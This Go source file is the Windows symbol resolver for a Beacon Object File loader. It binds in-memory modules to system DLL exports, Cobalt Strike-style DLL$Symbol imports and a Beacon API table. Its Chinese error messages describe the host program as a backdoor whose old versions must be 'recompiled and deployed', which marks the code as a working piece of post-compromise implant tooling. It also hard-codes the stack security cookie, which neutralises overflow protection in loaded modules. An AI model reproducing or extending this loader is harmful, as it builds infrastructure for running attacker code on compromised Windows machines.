//go:build windows

package bof

import (
	"fmt"
	"strings"
	"sync"
	"unsafe"
)

var (
	beaconAPI     map[string]uintptr
	apiOnce       sync.Once
	securityCheck uintptr

	dllMu    sync.Mutex
	dllCache = make(map[string]uintptr)
	expCache = make(map[string]uintptr)

	builtinMu      sync.Mutex
	securityCookie uintptr
	fltusedAddr    uintptr
)

// systemDLLs is searched in order for unresolved external symbols. The order
// puts the most common BOF dependencies first; misses are cached.
var systemDLLs = []string{
	"kernel32.dll", "ntdll.dll", "advapi32.dll", "user32.dll",
	"ws2_32.dll", "wininet.dll", "winhttp.dll", "shell32.dll",
	"shlwapi.dll", "ole32.dll", "oleaut32.dll", "gdi32.dll",
	"psapi.dll", "iphlpapi.dll", "bcrypt.dll", "crypt32.dll",
	"secur32.dll", "netapi32.dll", "wldap32.dll", "msvcrt.dll",
	"ucrtbase.dll", "version.dll", "userenv.dll", "wtsapi32.dll",
	"dbghelp.dll", "rpcrt4.dll", "setupapi.dll", "comctl32.dll",
	"comdlg32.dll", "mpr.dll", "sspicli.dll", "powrprof.dll",
}

var crtAliases = map[string][]string{
	"snprintf":  {"_snprintf", "snprintf"},
	"_snprintf": {"_snprintf", "snprintf"},
	"stricmp":   {"_stricmp", "stricmp"},
	"_stricmp":  {"_stricmp", "stricmp"},
	"strnicmp":  {"_strnicmp", "strnicmp"},
	"_strnicmp": {"_strnicmp", "strnicmp"},
	"time":      {"time", "_time64"},
	"_time64":   {"_time64", "time"},
	"strdup":    {"_strdup", "strdup"},
	"_strdup":   {"_strdup", "strdup"},
}

// winResolver resolves symbols that are neither defined in the object nor
// provided by the Beacon API. It is stateless; caches are package-level.
type winResolver struct{}

func (winResolver) Resolve(name string) (uintptr, error) {
	ensureBeaconAPI()
	if name == "" {
		return 0, fmt.Errorf("空符号名")
	}
	switch name {
	case "__security_cookie":
		return ensureSecurityCookie(), nil
	case "_fltused", "__fltused":
		return ensureFltused(), nil
	case "__security_check_cookie":
		if securityCheck != 0 {
			return securityCheck, nil
		}
	}
	if addr, ok := beaconAPI[name]; ok {
		return addr, nil
	}
	if isLoaderAPIName(name) {
		return 0, fmt.Errorf("后门加载器未提供 %s，旧版后门需重新编译部署", name)
	}
	if mod, fn, ok := SplitQualified(name); ok {
		return resolveQualified(mod, fn)
	}
	if isChkstk(name) {
		for _, dll := range []string{"ntdll.dll", "kernel32.dll"} {
			for _, n := range []string{"_chkstk", "__chkstk", "chkstk"} {
				if addr, err := resolveDLL(dll, n); err == nil {
					return addr, nil
				}
			}
		}
		return 0, fmt.Errorf("找不到栈探测函数 _chkstk")
	}
	if name == "__C_specific_handler" {
		for _, dll := range []string{"ntdll.dll", "kernel32.dll"} {
			if addr, err := resolveDLL(dll, name); err == nil {
				return addr, nil
			}
		}
	}
	for _, alias := range aliasesFor(name) {
		if addr, err := resolveAcrossDLLs(alias); err == nil {
			return addr, nil
		}
	}
	if addr, err := resolveAcrossDLLs(name); err == nil {
		return addr, nil
	}
	return 0, fmt.Errorf("未在系统 DLL 中找到符号")
}

func isChkstk(name string) bool {
	switch name {
	case "__chkstk", "_chkstk", "__chkstk_ms", "___chkstk_ms":
		return true
	}
	return false
}

// isLoaderAPIName 判断符号是否属于加载器自有命名空间（Beacon API 与
// toWideChar）。这类名字在系统 DLL 里不存在，未命中只可能是后门版本过旧：
// 报「需重新编译部署」而不是误导性的「未在系统 DLL 中找到」。
func isLoaderAPIName(name string) bool {
	return strings.HasPrefix(name, "Beacon") || name == "toWideChar"
}

func aliasesFor(name string) []string {
	if a, ok := crtAliases[name]; ok {
		return a
	}
	return []string{name}
}

// resolveQualified resolves CS-convention DLL$Symbol names. The module name is
// case-insensitive and gains a .dll suffix when missing. Failures name the
// module and export; there is no fallback to searching the bare name.
func resolveQualified(mod, fn string) (uintptr, error) {
	dll := mod
	if !strings.HasSuffix(strings.ToLower(dll), ".dll") {
		dll += ".dll"
	}
	addr, err := resolveDLL(dll, fn)
	if err != nil {
		return 0, fmt.Errorf("限定导入 %s$%s：%w", mod, fn, err)
	}
	return addr, nil
}

func resolveAcrossDLLs(name string) (uintptr, error) {
	var last error
	for _, dll := range systemDLLs {
		addr, err := resolveDLL(dll, name)
		if err == nil {
			return addr, nil
		}
		last = err
	}
	if last == nil {
		last = fmt.Errorf("未找到")
	}
	return 0, last
}

func loadDLL(name string) uintptr {
	dllMu.Lock()
	if h, ok := dllCache[name]; ok {
		dllMu.Unlock()
		return h
	}
	dllMu.Unlock()
	nb, err := cstrBytes(name)
	if err != nil {
		return 0
	}
	// GetModuleHandle first: already-loaded modules resolve without taking
	// the loader lock, so a BOF abandoned mid-LoadLibrary cannot deadlock a
	// later BOF's symbol binding.
	if h, _, _ := procGetModuleHandleA.Call(uintptr(unsafe.Pointer(&nb[0]))); h != 0 {
		dllMu.Lock()
		dllCache[name] = h
		dllMu.Unlock()
		return h
	}
	h, _, _ := procLoadLibraryA.Call(uintptr(unsafe.Pointer(&nb[0])))
	dllMu.Lock()
	dllCache[name] = h
	dllMu.Unlock()
	return h
}

func resolveDLL(dll, name string) (uintptr, error) {
	key := dll + "!" + name
	dllMu.Lock()
	if addr, ok := expCache[key]; ok {
		dllMu.Unlock()
		if addr == 0 {
			return 0, fmt.Errorf("%s!%s 不存在", dll, name)
		}
		return addr, nil
	}
	dllMu.Unlock()

	h := loadDLL(dll)
	if h == 0 {
		dllMu.Lock()
		expCache[key] = 0
		dllMu.Unlock()
		return 0, fmt.Errorf("LoadLibrary %s 失败", dll)
	}
	nb, err := cstrBytes(name)
	if err != nil {
		return 0, err
	}
	addr, _, _ := procGetProcAddress.Call(h, uintptr(unsafe.Pointer(&nb[0])))
	dllMu.Lock()
	expCache[key] = addr
	dllMu.Unlock()
	if addr == 0 {
		return 0, fmt.Errorf("%s!%s 不存在", dll, name)
	}
	return addr, nil
}

func ensureSecurityCookie() uintptr {
	builtinMu.Lock()
	defer builtinMu.Unlock()
	if securityCookie != 0 {
		return securityCookie
	}
	p, err := allocNative(8, pageReadWrite)
	if err != nil {
		return 0
	}
	*(*uint64)(unsafe.Pointer(p)) = 0x123456789abcdef0
	securityCookie = p
	return p
}

func ensureFltused() uintptr {
	builtinMu.Lock()
	defer builtinMu.Unlock()
	if fltusedAddr != 0 {
		return fltusedAddr
	}
	p, err := allocNative(4, pageReadWrite)
	if err != nil {
		return 0
	}
	*(*uint32)(unsafe.Pointer(p)) = 1
	fltusedAddr = p
	return p
}

// apiAddr returns a registered Beacon API callback by name.
func apiAddr(name string) uintptr {
	ensureBeaconAPI()
	return beaconAPI[name]
}
